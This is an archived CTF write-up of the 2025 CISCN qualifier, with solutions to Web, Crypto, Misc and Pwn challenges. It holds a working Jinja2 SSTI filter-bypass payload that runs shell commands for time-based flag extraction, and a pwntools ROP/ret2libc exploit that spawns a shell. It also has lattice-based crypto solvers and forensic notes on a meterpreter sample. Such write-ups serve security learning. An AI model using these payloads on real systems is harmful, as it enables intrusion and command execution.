---
title: 2025 CISCN 初赛题解
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/2025-ciscn-qual-wp
published_at: '2024-12-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 算法
- 题解
summary: 无话可说.jpg（
license: 版权归原作者所有
content_hash: sha256:e3de74fbf7a1ec2cfbfc76ba0de32bd8ba46b43cb79cf40f1d695c9ef9978ddb
---

> **原文标题**：2025 CISCN 初赛题解
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/2025-ciscn-qual-wp>
> **发布日期**：2024-12-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### Web

### W | Safe_Proxy | working：MasterLin

绕过waf+时间盲注：

```python
import requests
import time

def blind_injection_payload(guessed_char):
    url = "http://47.95.3.252:22626/"

    payload = (
        "{%set gl='_'*2+'globals'+'_'*2%}"
        "{%set bu='_'*2+'builtins'+'_'*2%}"
        "{%set im='_'*2+'i''mport'+'_'*2%}"
        "{%set as='so'[::-1]%}"
        "{{ g.pop[gl][bu][im](as)['p''open']('cat /flag | grep \""
        + guessed_char +
        "\" && sleep 5').read() }}"
    )
    response = requests.post(url, data={'code': payload})
    return response.elapsed.total_seconds()

def get_flag():
    guessed_char = "flag{"
    position = len(guessed_char)

    while True:
        for char in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789{}-":
            delay = blind_injection_payload(guessed_char + char)
            print(f"尝试读取位置 {position} 的字符: {char}")

            if delay > 4:
                guessed_char += char
                print(f"已找到 flag 的一部分: {guessed_char}")
                break

        position += 1

        if position > 100:
            print("未能找到完整的 flag.")
            break

    print("最终猜测的 flag:", guessed_char)

get_flag()

```

## Crypto

### F | rasnd | working：Astrageldon

第一部分：x1与x2很小，可以穷举，对于每个可能的(x1,x2)对，验证是否有

即可分解出q。

第二部分：我们知道，n-p-q=\varphi(n)-1，故

由于，。

在整数环上联立方程

即可分解n。

```
#sage

from rich.progress import track
from Crypto.Util.number import *

n,c,hint1,hint2=

for x1 in track(range(2**11)):
    for x2 in range(2**11):
        if n > gcd((hint1+0x114)*x2 - (hint2+0x514)*x1, n) > 1:
            q =  gcd((hint1+0x114)*x2 - (hint2+0x514)*x1, n)
            assert n % q == 0
            p = n // q
            print(long_to_bytes(pow(int(c),pow(int(0x10001),-1,int((p-1)*(q-1))),int(n))))

n,c,hint =

P.<p,q> = ZZ[]
print(factor(P.ideal(514*p-114*q-pow(hint,-1,n), p*q-n).groebner_basis()[1]))
q =
p = n//q
print(long_to_bytes(pow(int(c),pow(int(0x10001),-1,int((p-1)*(q-1))),int(n))))

```

### F | fffffhash | working：Astrageldon

已知，那么 ，也即哈希函数中的异或可以用加法来替代，并且差量操作数很小。据此我们可以将其转换为一个线性的操作：

其中都是作为未知数的小量，通过格基约化可以求出一组符合要求的解。

最后将差量转换为字节[m_i](https://www.notion.so/nvme0n1p/d8b8647d87694a108d2dd4a465bcb806?v=1ca8e90a565d42b1ae807e8cdab4527c&p=15f4fbcee387801b99a0f9ed64179bef&pm=s#)即可。

```python
n = 100
L = matrix(ZZ, n+2, n+2)
base_num = 0x6c62272e07bb014262b821756295c58d
x = 0x0000000001000000000000000000013b
MOD = 2**128
L[0,0] = MOD
for i in range(n):
    L[i+1,0] = pow(x, n-1-i, MOD) % MOD
    L[i+1,i+1] = 1
giao=201431453607244229943761366749810895688
L[-1,0] = (-giao + base_num * pow(x, n, MOD)) % MOD
L[-1,-1] = 2**8
L_ = L.LLL()

for v in L_:
    res = []
    if v[-1] == 256:
        print(v)
        base_num = 0x6c62272e07bb014262b821756295c58d
        v[-2] -= v[0]
        for b in v[1:-1]:
            base_num = (base_num * x) & (MOD - 1)
            res.append(base_num ^^ (base_num + b))
            base_num += b
        print(res)
        print(bytes(res))
        assert (base_num - giao) % MOD == 0
```

### F | LWEWL | working：Astrageldon

第一部分的公钥并没有对 `lwe_ciphertext_modulus`取模，数据的熵不够大，这就导致我们可以很容易地用格基约化等方法求出误差e与私钥s等信息。求出s后，考虑到

将 `lwe_cipher2` 减去 `lwe_cipher1 * s`，模去P即可得到明文的一字节。变换的过程中还需要加上P的若干整数倍以大致确保不越过[[0,Q)](https://www.notion.so/nvme0n1p/d8b8647d87694a108d2dd4a465bcb806?v=1ca8e90a565d42b1ae807e8cdab4527c&p=15f4fbcee387801b99a0f9ed64179bef&pm=s#)的界限。

第二部分需要写出多项式环上乘法的显示表达式以方便得到构造格所需的系数，我们可以引入若干占位元，每个占位元对应格基的一个自由度。我们希望从中恢复出s，而e的各系数分量均为小量，采用格基约化的方法对前述的格基进行规约即可。

```python
from rich.progress import track
from Crypto.Util.number import *

lwe_pubkey1, lwe_pubkey2 = load("lwe_public_key.sobj")
lwe_cipher1, lwe_cipher2 = load("lwe_ciphertext.sobj")

lwe_dimension = 2**9
lwe_num_samples = 2**9 + 2**6 + 2**5 + 2**2
pp = lwe_plaintext_modulus = next_prime(256)
qq = lwe_ciphertext_modulus = next_prime(1048576)

A = matrix(ZZ, lwe_pubkey1)
b = vector(ZZ, lwe_pubkey2)
L = block_matrix([
    [A.T.change_ring(ZZ), 0],
    [matrix(ZZ, b), 1],
])
L_ = L.LLL()
e = L_[0][:-1]/pp
s = A.change_ring(GF(qq)).solve_right((b - pp*e).change_ring(GF(qq)))

bb = []
for c1, c2 in track(zip(lwe_cipher1, lwe_cipher2), total = int(len(lwe_cipher1))):
    bb.append(ZZ(GF(qq)(c2)-(vector(GF(qq), c1)*s.change_ring(GF(qq))) + pp*1000) % pp)
print(bytes(bb))
# a3bc5491-fa53-4f47

a, b, f, rlwe_modulus = load("rlwe_ciphertext.sobj")
n = rlwe_dim = 64
names = ','.join(['x'] + [f's{i}' for i in range(n)])
p = rlwe_modulus
P = PolynomialRing(GF(rlwe_modulus), names = names)
x = P.gen(0)
a = sum(aa*x^i for i,aa in enumerate(list(a)))
b = sum(bb*x^i for i,bb in enumerate(list(b)))
f = sum(ff*x^i for i,ff in enumerate(list(f)))

Q = P.quo(f)
s = P.gens()[1:]
t = Q(sum(a.monomial_coefficient(x^i)*x^i for i in range(n))) * Q(sum(s_*x^i for i,s_ in enumerate(list(s))))
tl = t.lift()
tm = tl.monomials()
tc = tl.coefficients()

L = zero_matrix(ZZ, n + n + 1, n + n + 1)
for c, m in zip(tc, tm):
    j = m.degree(x)
    i = s.index(m // x^j)
    L[i, j] = c

for j in range(n):
    L[j + n, j] = p
    L[j, j + n] = 1
    L[n + n, j] = -b.monomial_coefficient(x^j)
L[n + n, n + n] = 1

L_ = L.LLL()
print(bytes(abs(x) for x in L_[0]))
# -8819-856a8fe5ada0
```

## Misc

### W | zeroshell | working：LiBr

![](./images/01.webp)

1. RCE可以读取默认密码，web ui 里开启 ssh 就能登录。然后 find 就能找到 flag。在/DB/_DB.001/flag或者/Database/flag中。

![](./images/02.webp)

1. 拿到 shell 之后netstat -ano能看到定时往外连接的部分。

![](./images/03.webp)

1. 通过netstat -tp可以看到 pid，查看进程可以找到/proc/$pid/environ，注意到有一个叫做.nginx的东西。在 tmp 目录下可以找到

### W | WinFT | working：LiBr

1. 好像直接丢云沙箱就能出来了。。是个 msf HTTP reverse meterpreter。

![](./images/04.webp)

### W | sc05_1 | working：LiBr

1. excel tcp 选项卡里搜题目中给定 ip1，就能找到。

## Pwn

### W | novel1 | working：LiBr

wp写在part2的copy里有栈溢出，需要构造unorderedmap的hash冲突，逆向发现为mod59

调试发现key的高位不清空，寻找gadget栈迁移的author处，后面ret2libc

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*
import re
import os
from pwn import *
context(arch='amd64', os='linux', log_level='debug')
context.terminal = ['tmux', 'splitw', '-h']
local = 1
ip = ""
port = 8888
ELF_PATH="./novel1"
LIBC_PATH="/lib/x86_64-linux-gnu/libc.so.6"
if local:
    p = process(ELF_PATH)
else:
    p = remote(ip,port)
elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)
script = '''
    b *0x402CD0
'''
def dbg():
    if local:
        gdb.attach(p,script)
    pause()
def cmd(c):
    p.sendlineafter(b"Chapter:",str(c).encode())

def part1(Blood,Evidence):
    cmd(1)
    p.sendlineafter(b"Blood:",str(Blood).encode())
    p.sendlineafter(b"Evidence:",str(Evidence).encode())
def part2(Blood):
    cmd(2)
    p.sendlineafter(b"Blood:",str(Blood).encode())
dbg()
pop_rax_rsp_rbp_ret = 0x00000000004025be #: pop rax ; pop rsp ; pop rdi ; nop ; pop rbp ; ret
pop_rdi_rbp_ret = 0x00000000004025c0
pop_rsi_rbp_ret = 0x000000000040494e #: pop rsi ; pop rbp ; ret
rewrite = 0x40283C
author = 0x40A540

payload = p64(pop_rdi_rbp_ret) + p64(elf.got['puts']) + p64(0x0) + p64(elf.plt['puts']) + p64(rewrite) + p64(rewrite) + p64(0x4027A7)
payload = payload.rjust(0x78,b'a')
p.sendlineafter(b"Author: ",payload)
for i in range(0x20):
    if(i == 0x11):
        part1(0x11*59 + 54,pop_rax_rsp_rbp_ret)
    elif(i == 0x12):
        part1(0x12*59 + 54,0x40a580-0x10)
    else:
        part1(59*i + 54,i)
part2(54)
puts_addr = u64(p.recvuntil(b"\x7f")[-6:].ljust(8,b"\x00"))
libc_base = puts_addr - libc.symbols['puts']
info("libc_base: " + hex(libc_base))
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))
gets = libc_base + libc.symbols['gets']
payload = p64(0x4025c0+1)*(0x10-5) + p64(pop_rdi_rbp_ret) + p64(author) + p64(author+0x200) + p64(gets)
p.sendline(payload)
payload = p64(0x4025c3)*0x101 + p64(pop_rdi_rbp_ret) + p64(binsh) + p64(author+0x200) + p64(system)
p.sendline(payload)
p.interactive()
```
